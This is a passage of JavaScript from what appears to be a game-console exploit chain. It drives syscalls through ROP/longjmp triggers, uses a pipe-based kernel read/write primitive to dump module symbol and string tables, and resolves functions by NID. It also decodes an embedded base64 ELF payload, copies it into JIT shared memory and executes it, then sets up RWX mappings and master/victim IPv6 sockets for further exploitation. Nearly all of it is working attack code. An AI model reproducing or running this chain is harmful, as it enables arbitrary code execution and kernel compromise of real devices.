p12_frame(3, p12fdHitFd, stage.backing + 0x18000, 0x200); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynprim-hdr', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynPrimary.toString(16)}|next=0x${p12fdReadQ(0x18000).toString(16)}|h=0x${p12fdReadQ(0x18028).toString(16)}|q78=0x${p12fdReadQ(0x18078).toString(16)}|q80=0x${p12fdReadQ(0x18080).toString(16)}|q148=0x${p12fdReadQ(0x18148).toString(16)}|k1=${k1Count}`);
p12DynOut = '';
for (p12SegI = 0; p12SegI < 0x100; p12SegI += 8) { if (p12fdReadQ(0x18000 + p12SegI) !== 0n && p12DynOut.length < 1600) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12fdReadQ(0x18000 + p12SegI).toString(16); }
probePost('p12esc2-dynprim-q0', p12DynOut.slice(0, 1700));
p12DynOut = '';
for (p12SegI = 0x100; p12SegI < 0x200; p12SegI += 8) { if (p12fdReadQ(0x18000 + p12SegI) !== 0n && p12DynOut.length < 1600) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12fdReadQ(0x18000 + p12SegI).toString(16); }
probePost('p12esc2-dynprim-q1', p12DynOut.slice(0, 1700));
p12MemAddr = p12fdReadQ(0x18108); p12MemLen = Number(p12fdReadQ(0x18100));
p12Mem = read_memory(p12MemAddr, 0x100, 'Q108');
p12MemHex = '';
for (p12SegI = 0; p12SegI < 0x40; p12SegI++) p12MemHex += (p12Mem[p12SegI] < 16 ? '0' : '') + p12Mem[p12SegI].toString(16);
p12MemStr = '';
for (p12SegI = 0; p12SegI < p12Mem.length; p12SegI++) { p12MemChar = p12Mem[p12SegI]; if (p12MemChar >= 32 && p12MemChar < 127) p12MemStr += String.fromCharCode(p12MemChar); else if (p12MemStr.length >= 4) p12MemStr += ' '; else p12MemStr = ''; }
probePost('p12esc2-modq108', `addr=0x${p12MemAddr.toString(16)}|q100=0x${p12MemLen.toString(16)}|hex=${p12MemHex}|str=${p12MemStr.slice(0, 200)}`);
// 591 dynlib_dlsym with known SDK export names
p12DlsymName = 'sceKernelDlsym';
for (p12SegI = 0; p12SegI < p12DlsymName.length; p12SegI++) stage_raw[0x1C000 + p12SegI] = p12DlsymName.charCodeAt(p12SegI);
stage_raw[0x1C000 + p12DlsymName.length] = 0; stage_write64(stage_view, 0x1C100, 0n);
p12_frame(591, p12LkHnd, stage.backing + 0x1C000, stage.backing + 0x1C100, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlsymRv = stage_view.getUint32(RESULT_OFF, true); p12DlsymOut = p12fdReadQ(0x1C100);
probePost('p12esc2-dlsym-sceDlsym', `rv=0x${hex32(p12DlsymRv)}|out=0x${p12DlsymOut.toString(16)}|k1=${k1Count}`);
p12DlsymName = 'getpid';
for (p12SegI = 0; p12SegI < p12DlsymName.length; p12SegI++) stage_raw[0x1C000 + p12SegI] = p12DlsymName.charCodeAt(p12SegI);
stage_raw[0x1C000 + p12DlsymName.length] = 0; stage_write64(stage_view, 0x1C100, 0n);
p12_frame(591, p12LkHnd, stage.backing + 0x1C000, stage.backing + 0x1C100, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlsymRv = stage_view.getUint32(RESULT_OFF, true); p12DlsymOut = p12fdReadQ(0x1C100);
probePost('p12esc2-dlsym-getpid', `rv=0x${hex32(p12DlsymRv)}|out=0x${p12DlsymOut.toString(16)}|k1=${k1Count}`);
p12DlsymName = 'malloc';
for (p12SegI = 0; p12SegI < p12DlsymName.length; p12SegI++) stage_raw[0x1C000 + p12SegI] = p12DlsymName.charCodeAt(p12SegI);
stage_raw[0x1C000 + p12DlsymName.length] = 0; stage_write64(stage_view, 0x1C100, 0n);
p12_frame(591, p12LibcHnd, stage.backing + 0x1C000, stage.backing + 0x1C100, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlsymRv = stage_view.getUint32(RESULT_OFF, true); p12DlsymOut = p12fdReadQ(0x1C100);
probePost('p12esc2-dlsym-malloc', `rv=0x${hex32(p12DlsymRv)}|out=0x${p12DlsymOut.toString(16)}|k1=${k1Count}`);
// SDK dynlib_obj_t +0x148 = dynsec pointer; read dynlib_dynsec_t (0x120 bytes)
p12DynReadTarget = p12fdReadQ(0x18148);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000012000000120n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x1C200, 0x120); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynsec', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|ptr=0x${p12DynReadTarget.toString(16)}|sysvec=0x${p12fdReadQ(0x1C210).toString(16)}|size=0x${p12fdReadQ(0x1C220).toString(16)}|symtab=0x${p12fdReadQ(0x1C228).toString(16)}|symsz=0x${p12fdReadQ(0x1C230).toString(16)}|strtab=0x${p12fdReadQ(0x1C238).toString(16)}|strsz=0x${p12fdReadQ(0x1C240).toString(16)}|pltrela=0x${p12fdReadQ(0x1C248).toString(16)}|pltrelasz=0x${p12fdReadQ(0x1C250).toString(16)}|rela=0x${p12fdReadQ(0x1C258).toString(16)}|relasz=0x${p12fdReadQ(0x1C260).toString(16)}|hash=0x${p12fdReadQ(0x1C268).toString(16)}|hashsz=0x${p12fdReadQ(0x1C270).toString(16)}|dynamic=0x${p12fdReadQ(0x1C278).toString(16)}|dynsz=0x${p12fdReadQ(0x1C280).toString(16)}|comment=0x${p12fdReadQ(0x1C288).toString(16)}|commentsz=0x${p12fdReadQ(0x1C290).toString(16)}|sce_dynlib=0x${p12fdReadQ(0x1C298).toString(16)}|sce_dynlibsz=0x${p12fdReadQ(0x1C2A0).toString(16)}|buckets=0x${p12fdReadQ(0x1C2B8).toString(16)}|bucketssz=0x${p12fdReadQ(0x1C2C0).toString(16)}|nbuckets=0x${hex32(stage_view.getUint32(0x1C2C8, true))}|chains=0x${p12fdReadQ(0x1C2D0).toString(16)}|chainssz=0x${p12fdReadQ(0x1C2D8).toString(16)}|nchains=0x${hex32(stage_view.getUint32(0x1C2E0, true))}|k1=${k1Count}`);
// Dump primary module symtab via kernel R/W (chunks of 0x2000 into stage 0x1A000)
p12KreadAddr = p12fdReadQ(0x1C228); p12KreadSize = Number(p12fdReadQ(0x1C230)); p12SymBuf = new Uint8Array(p12KreadSize);
for (p12SegI = 0; p12SegI < p12KreadSize; p12SegI += 0x2000) {
 p12KreadChunk = Math.min(0x2000, p12KreadSize - p12SegI);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 stage_write64(stage_view, p12rtHdr + 0x00, BigInt(p12KreadChunk) * 0x100000001n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KreadAddr + BigInt(p12SegI));
 p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + 0x1A000, p12KreadChunk); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 for (p12DumpI = 0; p12DumpI < p12KreadChunk; p12DumpI++) p12SymBuf[p12SegI + p12DumpI] = stage_raw[0x1A000 + p12DumpI];
}
// Dump primary module strtab via kernel R/W
p12KreadAddr = p12fdReadQ(0x1C238); p12KreadSize = Number(p12fdReadQ(0x1C240)); p12StrBuf = new Uint8Array(p12KreadSize);
for (p12SegI = 0; p12SegI < p12KreadSize; p12SegI += 0x2000) {
 p12KreadChunk = Math.min(0x2000, p12KreadSize - p12SegI);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 stage_write64(stage_view, p12rtHdr + 0x00, BigInt(p12KreadChunk) * 0x100000001n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12KreadAddr + BigInt(p12SegI));
 p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12_frame(3, p12fdHitFd, stage.backing + 0x1A000, p12KreadChunk); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 for (p12DumpI = 0; p12DumpI < p12KreadChunk; p12DumpI++) p12StrBuf[p12SegI + p12DumpI] = stage_raw[0x1A000 + p12DumpI];
}
probePost('p12esc2-dynbufs', `symsz=0x${p12SymBuf.length.toString(16)}|strsz=0x${p12StrBuf.length.toString(16)}|sym0=0x${p12SymBuf[0].toString(16)}${p12SymBuf[1].toString(16)}${p12SymBuf[2].toString(16)}${p12SymBuf[3].toString(16)}|str0=${String.fromCharCode(p12StrBuf[0], p12StrBuf[1], p12StrBuf[2], p12StrBuf[3])}|k1=${k1Count}`);
p12SymCount = Math.floor(p12SymBuf.length / 24); p12DynOut = '';
p12Nids = ['LwG8g3niqwA', 'HoLVWNanBBc', 'ciYaJofC6tg', 'rTXw65xmLIA', 'L-Q3LEjIbgA'];
for (p12NidIdx = 0; p12NidIdx < p12Nids.length; p12NidIdx++) {
 p12Nid = p12Nids[p12NidIdx]; p12FindOffset = -1;
 for (p12DumpI = 0; p12DumpI <= p12StrBuf.length - 11; p12DumpI++) {
  p12Match = 1;
  for (p12MatchJ = 0; p12MatchJ < 11; p12MatchJ++) { if (p12StrBuf[p12DumpI + p12MatchJ] !== p12Nid.charCodeAt(p12MatchJ)) { p12Match = 0; break; } }
  if (p12Match) { p12FindOffset = p12DumpI; break; }
 }
 p12SymVal = 0n; p12SymType = 0;
 if (p12FindOffset >= 0) {
  for (p12SymIdx = 0; p12SymIdx < p12SymCount; p12SymIdx++) {
   p12SymOff = p12SymIdx * 24;
   if (((p12SymBuf[p12SymOff] | (p12SymBuf[p12SymOff + 1] << 8) | (p12SymBuf[p12SymOff + 2] << 16) | (p12SymBuf[p12SymOff + 3] << 24)) >>> 0) === p12FindOffset) {
    p12SymVal = 0n;
    for (p12MatchJ = 0; p12MatchJ < 8; p12MatchJ++) p12SymVal |= BigInt(p12SymBuf[p12SymOff + 8 + p12MatchJ]) << (8n * BigInt(p12MatchJ));
    p12SymType = p12SymBuf[p12SymOff + 4] & 0xf; break;
   }
  }
 }
 p12DynOut += '|' + p12Nid + ':off=0x' + (p12FindOffset >= 0 ? p12FindOffset.toString(16) : 'NF') + ':addr=0x' + (p12LkBase + p12SymVal).toString(16) + ':type=' + p12SymType;
 if (p12Nid === 'HoLVWNanBBc' && p12FindOffset >= 0) p12GetpidAddr = p12LkBase + p12SymVal;
}
probePost('p12esc2-nidscan', p12DynOut.slice(0, 1700));
// Minimal ELF loader test: build ET_DYN image, apply RELATIVE, copy into jitshm RW alias, execute at RX
p12ElfBin = atob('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');
p12ElfRaw = new Uint8Array(p12ElfBin.length);
for (p12DumpI = 0; p12DumpI < p12ElfRaw.length; p12DumpI++) p12ElfRaw[p12DumpI] = p12ElfBin.charCodeAt(p12DumpI);
p12ElfRes = p12BuildElfImage(p12ElfRaw, p12JxRx, 0x4000);
for (p12DumpI = 0; p12DumpI < 0x400; p12DumpI++) stage_raw[0x1A000 + p12DumpI] = p12ElfRes.image[p12DumpI];
probePost('p12esc2-elf-load', `raw=${p12ElfRaw.length}|entry=0x${p12ElfRes.entry.toString(16)}|rx=0x${p12JxRx.toString(16)}|bias=0x${p12ElfRes.bias.toString(16)}|rel=0x${p12fdReadQ(0x1A2D0).toString(16)}|k1=${k1Count}`);
p12_frame(4, p12JxNewWfd, stage.backing + 0x1A000, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12ElfWr = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12JxNewRfd, p12JxRwNum, 0x400); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12ElfRd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-elf-copy', `wr=0x${hex32(p12ElfWr)}|rd=0x${hex32(p12ElfRd)}|k1=${k1Count}`);
stage_write64(stage_view, p12JxArgOff + 0x40, 0n); stage_write64(stage_view, p12JxArgOff + 0x48, 0n);
triggerK1(stage.backing + p12JxArgOff, p12ElfRes.entry);
p12ElfPtr = p12fdReadQ(p12JxArgOff + 0x40); p12ElfMagic = p12fdReadQ(p12JxArgOff + 0x48); p12ElfExpect = p12JxRx + 0x2d8n;
probePost('p12esc2-elf-exec', `ptr=0x${p12ElfPtr.toString(16)}|expect=0x${p12ElfExpect.toString(16)}|magic=0x${p12ElfMagic.toString(16)}|ok=${(p12ElfPtr === p12ElfExpect && p12ElfMagic === 0x1122334455667788n) ? 1 : 0}|k1=${k1Count}`);
// Probe infrastructure for a real SDK payload: large jitshm, pipe, IPv6 UDP sockets + setsockopt
p12_frame(533, 0, 0x80000, 7, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdJxCreate = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-ld-jx-create', `fd=0x${hex32(p12LdJxCreate)}|signed=${p12LdJxCreate}|k1=${k1Count}`);
p12fdSpin(100);
p12_frame(534, p12LdJxCreate >= 0 ? p12LdJxCreate : 0, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdJxAlias = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-ld-jx-alias', `alias=0x${hex32(p12LdJxAlias)}|signed=${p12LdJxAlias}|k1=${k1Count}`);
p12fdSpin(100);
p12_frame(477, 0, 0x80000, 5, 1, p12LdJxCreate >= 0 ? p12LdJxCreate : 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdRx = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
p12LdRxNum = Number(p12LdRx & 0xffffffffffffn);
probePost('p12esc2-ld-jx-rx', `rx=0x${p12LdRx.toString(16)}|signed=${stage_view.getInt32(RESULT_OFF, true)}|k1=${k1Count}`);
p12fdSpin(100);
p12_frame(477, 0, 0x80000, 3, 1, p12LdJxAlias >= 0 ? p12LdJxAlias : 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdRw = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
p12LdRwNum = Number(p12LdRw & 0xffffffffffffn);
probePost('p12esc2-ld-jx-rw', `rw=0x${p12LdRw.toString(16)}|signed=${stage_view.getInt32(RESULT_OFF, true)}|k1=${k1Count}`);
p12fdSpin(100);
p12_frame(477, 0, 0x80000, 7, 1, p12LdJxCreate >= 0 ? p12LdJxCreate : 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdRwx = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
p12LdRwxNum = Number(p12LdRwx & 0xffffffffffffn);
p12ElfUseRwx = (p12LdRwxNum > 0x10000 && p12LdRwxNum < 0x800000000000) ? 1 : 0;
probePost('p12esc2-ld-jx-rwx', `rwx=0x${p12LdRwx.toString(16)}|ok=${p12ElfUseRwx}|k1=${k1Count}`);
if (p12ElfUseRwx) {
 p12ElfBase = p12LdRwx; p12ElfDstNum = p12LdRwxNum;
} else {
 p12fdSpin(100);
 p12_frame(477, p12LdRxNum + 0x10000, 0x9000, 3, 0x11, p12LdJxAlias >= 0 ? p12LdJxAlias : 0, 0x10000);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12LdOv1 = stage_view.getInt32(RESULT_OFF, true);
 p12fdSpin(100);
 p12_frame(477, p12LdRxNum + 0x1c000, 0x42000, 3, 0x11, p12LdJxAlias >= 0 ? p12LdJxAlias : 0, 0x1c000);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 p12LdOv2 = stage_view.getInt32(RESULT_OFF, true);
 p12ElfBase = p12LdRx; p12ElfDstNum = p12LdRwNum;
 probePost('p12esc2-ld-jx-ovr', `ov1=${p12LdOv1}|ov2=${p12LdOv2}|rx=0x${p12LdRx.toString(16)}|rw=0x${p12LdRw.toString(16)}|k1=${k1Count}`);
}
p12_frame(687, stage.backing + 0x1D000, 0, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdPipeRv = stage_view.getInt32(RESULT_OFF, true);
p12LdPipeRfd = stage_view.getInt32(0x1D000, true); p12LdPipeWfd = stage_view.getInt32(0x1D004, true);
probePost('p12esc2-ld-pipe', `rv=${p12LdPipeRv}|rfd=${p12LdPipeRfd}|wfd=${p12LdPipeWfd}|k1=${k1Count}`);
p12_frame(97, 28, 2, 17, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdMaster = stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 28, 2, 17, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdVictim = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-ld-sock', `master=${p12LdMaster}|victim=${p12LdVictim}|k1=${k1Count}`);
stage_view.setUint32(0x1D100, 20, true); stage_view.setUint32(0x1D104, 41, true); stage_view.setUint32(0x1D108, 61, true);
stage_view.setUint32(0x1D10C, 0, true); stage_view.setUint32(0x1D110, 0, true); stage_view.setUint32(0x1D114, 0, true);
for (p12DumpI = 0; p12DumpI < 20; p12DumpI++) stage_raw[0x1D140 + p12DumpI] = 0;
p12_frame(105, p12LdMaster >= 0 ? p12LdMaster : 0, 41, 25, stage.backing + 0x1D100, 24, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdSetM = stage_view.getInt32(RESULT_OFF, true);
p12_frame(105, p12LdVictim >= 0 ? p12LdVictim : 0, 41, 46, stage.backing + 0x1D140, 20, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12LdSetV = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-ld-setopt', `setM=${p12LdSetM}|setV=${p12LdSetV}|k1=${k1Count}`);
p12DynOut = '';
p12_frame(97, 1, 1, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|unixst=' + stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 1, 2, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|unixdg=' + stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 2, 1, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|inetst=' + stage_view.getInt32(RESULT_OFF, true);
p12_frame(97, 2, 2, 17, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12DynOut += '|inetdg=' + stage_view.getInt32(RESULT_OFF, true);
